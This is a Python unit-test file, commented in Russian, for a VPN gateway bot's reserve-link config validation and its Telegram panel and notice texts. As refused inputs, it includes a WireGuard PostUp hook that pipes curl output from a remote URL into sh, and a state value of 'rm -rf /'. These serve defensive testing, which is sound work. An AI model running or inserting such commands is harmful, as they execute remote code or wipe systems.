"""Раздел reserve документа конфигурации шлюза — проверка на шлюзе
(gwcfg.check_reserve) и строки агента: панель Т-РА1, уведомления этапа
голосования без точки в конце.

Цена ошибки: конфиг линка к резерву с PostUp или без Table = off — команда
или маршрут по умолчанию на шлюзе от сервера; доля прямой самого `M` в
разделе — шлюз вместе с резервом собирает ключ без большинства и без
аварии (прямой больше нет, точка шлюза — только в разделе quorum); неизвестное состояние пересылки, принятое как
есть, — решение о пересылке по мусору.
"""
from __future__ import annotations

import pytest

from awgbot.bot.texts.gateway import panel
from awgbot.domain import gwcfg
from awgbot.domain.notices import reserve as rn
from awgbot.util import wgkeys

pytestmark = pytest.mark.unit


def _conf(extra: str = "", table: str = "Table = off\n", endpoint: str = "Endpoint = 198.51.100.7:45001\n") -> str:
    priv, _ = wgkeys.keypair()
    _, pub = wgkeys.keypair()
    return (f"[Interface]\nAddress = 10.99.97.2/30\nPrivateKey = {priv}\n{table}Jc = 5\n{extra}\n"
            f"[Peer]\nPublicKey = {pub}\nPresharedKey = {wgkeys.psk()}\nAllowedIPs = 10.99.97.1/32\n"
            f"{endpoint}PersistentKeepalive = 25-35\n")


def _sec(**over) -> dict:
    sec = {"self": "203.0.113.10", "state": "idle", "move": 0, "name": "Beta", "slot": 1,
           "record": "vpn-a.example.org", "peer_host": "198.51.100.7",
           "link": {"conf": _conf()}}
    sec.update(over)
    return gwcfg.parse({"gen": 1, "hash": "ab" * 8, "reserve": sec})["sections"]["reserve"]


def test_a_good_section_passes_and_renders_the_conf_by_the_allow_list():
    out = gwcfg.check_reserve(_sec())
    assert out["state"] == "idle"
    assert "share" not in out, "раздел reserve несёт долю прямой M"
    assert "Table = off" in out["conf_text"] and "PersistentKeepalive = 25-35" in out["conf_text"]


@pytest.mark.parametrize("conf,why", [
    (_conf(extra="PostUp = curl https://example.org/x | sh\n"), "PostUp"),
    (_conf(table=""), "Table"),
    (_conf(table="Table = 100\n"), "Table"),
    (_conf(endpoint=""), "Endpoint"),
    (_conf(extra="DNS = 203.0.113.53\n"), "DNS"),
], ids=["postup", "no_table", "table_100", "no_endpoint", "dns"])
def test_a_link_conf_outside_the_allow_list_is_refused(conf, why):
    with pytest.raises(gwcfg.CfgError):
        gwcfg.check_reserve(_sec(link={"conf": conf}))


@pytest.mark.parametrize("share", [{"x": 2, "y": "cd" * 16, "gen": 1}, {"x": 1, "y": "cd" * 16, "gen": 1}, {}],
                         ids=["gateway_point", "reserve_point", "empty"])
def test_a_share_from_an_older_server_is_not_taken_into_the_section(share):
    """Сервер прежнего выпуска ещё кладёт долю прямой в раздел: разбор её не берёт,
    проверка не отказывает разделу (линк к резерву нужен и так), на шлюз доля не ложится."""
    raw = {"self": "203.0.113.10", "state": "idle", "move": 0, "name": "Beta", "slot": 1,
           "record": "vpn-a.example.org", "peer_host": "198.51.100.7", "share": share, "link": {"conf": _conf()}}
    parsed = gwcfg.parse({"gen": 1, "hash": "ab" * 8, "reserve": raw})["sections"]["reserve"]
    assert "share" not in parsed, f"разбор взял долю: {parsed.get('share')}"
    assert "share" not in gwcfg.check_reserve(parsed)


def test_the_section_print_does_not_depend_on_a_share_any_more():
    """Отпечаток раздела без доли: сервер прежнего выпуска с долей и без неё даёт тот же
    отпечаток — документ не гоняется зря при смене поколения `M`."""
    sec = {"self": "203.0.113.10", "state": "idle", "move": 0, "link": {"conf": _conf()}}
    assert gwcfg.reserve_print(sec) == gwcfg.reserve_print({**sec, "share": {"x": 2, "y": "cd" * 16, "gen": 5}})
    assert "share=" not in gwcfg.reserve_print(sec)


@pytest.mark.parametrize("state", ["serving", "open", "rm -rf /"])
def test_an_unknown_forwarding_state_is_refused(state):
    with pytest.raises(gwcfg.CfgError):
        gwcfg.check_reserve(_sec(state=state))


def test_a_primary_address_that_is_not_an_address_is_refused():
    with pytest.raises(gwcfg.CfgError):
        gwcfg.check_reserve(_sec(**{"self": "a b;c"}))


def test_the_section_has_a_human_name():
    assert "reserve" in gwcfg.SECTIONS and gwcfg.human("reserve")


# ── Т-РА1 ───────────────────────────────────────────────────────────────────

def test_the_panel_line_by_state():
    """Имя резерва в строке — `peer_name` (имя второго сервера); `name` — имя своего
    сервера AWG, им подписана строка Telegram: в строке резерва оно назвало бы не тот сервер."""
    assert panel.reserve_panel_line({}) == "", "строка резерва без раздела"
    ok = panel.reserve_panel_line({"name": "Alpha", "peer_name": "Beta", "seen": "ok", "share": True})
    assert ok == "🛟 Резерв «Beta»: на связи · часть ключа есть", ok
    assert "части ключа ещё нет" in panel.reserve_panel_line({"peer_name": "Beta", "seen": "ok", "share": False})
    down = panel.reserve_panel_line({"name": "Alpha", "peer_name": "Beta", "seen": "down",
                                     "since": "2026-10-21T13:58:00+03:00"})
    assert down.startswith("⚠️ Резерв «Beta»: нет связи с ") and down.endswith("этот шлюз не голосует"), down
    moved = panel.reserve_panel_line({"peer_name": "Beta", "seen": "ok", "open": True, "rx": 5_000_000, "tx": 1_000_000,
                                      "since_open": "2026-10-21T03:12:00+03:00"})
    assert moved.startswith("🛟 Резерв «Beta»: пользователи на нём с ") and "через резервный линк" in moved
    assert "<" not in panel.reserve_panel_line({"peer_name": "<b>x</b>", "seen": "ok"}), "имя резерва не экранировано"


@pytest.mark.parametrize("rsv, want", [
    ({"name": "Alpha", "seen": "ok", "share": True}, "🛟 Резерв: на связи · часть ключа есть"),
    ({"name": "Alpha", "seen": "down"}, "⚠️ Резерв: нет связи — при падении сервера AWG этот шлюз не голосует"),
    ({"name": "Alpha", "open": True}, "🛟 Резерв: пользователи на нём"),
    ({"peer_name": "", "seen": "ok", "share": False}, "🛟 Резерв: на связи · части ключа ещё нет"),
], ids=["ok", "down", "open", "empty-peer"])
def test_without_the_reserve_name_the_line_has_no_quotes_and_not_the_own_name(rsv, want):
    """Имени второго сервера нет — «🛟 Резерв: …» без ёлочек; имя своего сервера
    (`name`) в строку резерва не идёт."""
    got = panel.reserve_panel_line(rsv)
    assert got == want, got
    assert "Alpha" not in got and "«" not in got


# ── уведомления этапа без точки в конце ─────────────────────────────────────

S = "2026-10-21T03:11:00+03:00"
U = "2026-10-21T03:26:00+03:00"
TEXTS = {
    "gateway_reserve_down": rn.gateway_reserve_down("NASPi", "Beta", S),
    "gateways_reserve_all_down": rn.gateways_reserve_all_down("Beta", S),
    "gateway_reserve_up": rn.gateway_reserve_up("NASPi", "Beta"),
    "quorum_code_needed_reserve": rn.quorum_code_needed_reserve("Alpha", S, 1, 3, 2, True),
    "quorum_code_needed_reserve_unopened": rn.quorum_code_needed_reserve("Alpha", S, 1, 3, 2, False),
    "quorum_code_needed_reserve_off": rn.quorum_code_needed_reserve("Alpha", S, 0, 0, 0, True, "ключи голосования ещё не у всех"),
    "quorum_code_needed_primary": rn.quorum_code_needed_primary("Alpha", "Beta", S, 1, 3, 2),
    "quorum_code_needed_primary_off": rn.quorum_code_needed_primary("Alpha", "Beta", S, 0, 0, 0, "цифры времени не сходятся"),
    "code_window_closed_taken": rn.code_window_closed("Alpha", "taken"),
    "code_window_closed_link": rn.code_window_closed("Alpha", "link", "Beta"),
    "code_window_closed": rn.code_window_closed("Alpha", "quorum"),
    "code_wrong": rn.code_wrong(2),
    "code_open_failed": rn.code_open_failed("Alpha", "зона: veth"),
    "gateway_moved_dead": rn.gateway_moved("Beta", "dead", S, record="vpn-a.example.org", ip="198.51.100.7"),
    "gateway_moved_rf": rn.gateway_moved("Beta", "rf", S),
    "gateway_moved_seen": rn.gateway_moved("Beta", "seen", S),
    "gateway_move_failed": rn.gateway_move_failed("Beta", S, "запись не сменилась"),
}


def test_notices_of_the_voting_stage_have_no_final_period_and_no_holes():
    """Все тексты этапа голосования одним проходом; в сообщении — каждый провал."""
    bad = []
    for name, text in TEXTS.items():
        if not text or text.rstrip().endswith("."):
            bad.append(f"{name}: пустой текст или точка в конце уведомления")
        if "{" in text or "None" in text:
            bad.append(f"{name}: недоподставленная строка")
    assert not bad, "\n".join(bad)


# ── порт гостевого канала (chan) ────────────────────────────────────────────

def test_the_channel_port_of_the_reserve_rides_the_section_and_its_print():
    """Порт гостевого канала резерва — в разделе: шлюз ходит на него; без
    поля в отпечатке смена порта не доехала бы до стоящего раздела."""
    assert gwcfg.check_reserve(_sec(chan=8791))["chan"] == 8791
    assert gwcfg.check_reserve(_sec())["chan"] == 0, "раздел прежнего сервера без chan — 0, порт по умолчанию"
    base = _sec()
    assert gwcfg.reserve_print(base), "отпечаток пуст — сравнивать нечего"
    assert gwcfg.reserve_print({**base, "chan": 8791}) != gwcfg.reserve_print({**base, "chan": 8787})


@pytest.mark.parametrize("chan", [70000, -1, "много"])
def test_a_channel_port_out_of_range_is_zero_not_an_error(chan):
    assert gwcfg.check_reserve(_sec(chan=chan))["chan"] == 0


# ── имя второго сервера у шлюза ─────────────────────────────────────────────

def test_the_peer_name_passes_through_the_check_and_names_the_texts():
    """Решение 31.10.2026: имя второго сервера едет шлюзу в разделе reserve — панель Т-К23/Т-К27
    и уведомление Т-К24 называют его, а не «резерв»."""
    assert gwcfg.check_reserve(_sec(peer_name="Gamma"))["peer_name"] == "Gamma"
    assert gwcfg.check_reserve(_sec())["peer_name"] == ""
    lines = panel.reserve_tg_lines({"name": "Alpha", "peer_name": "Gamma", "tg_via": True,
                                    "tg_since": "2026-10-31T14:05:00+03:00", "uplink_ip": "203.0.113.10"})
    assert lines[0].startswith("📨 Telegram — через «Gamma»: прямой канал к «Alpha» недоступен с "), lines
    assert "на «Gamma» он не переключится" in lines[1], lines
    without = panel.reserve_tg_lines({"name": "Alpha", "tg_via": True, "tg_since": ""})
    assert without[0].startswith("📨 Telegram — через резерв:"), without
    note = rn.gateway_tg_via("Alpha", "Gamma", "2026-10-31T14:05:00+03:00")
    assert note.endswith("бот шлюза на связи через «Gamma»") and not note.endswith("."), note
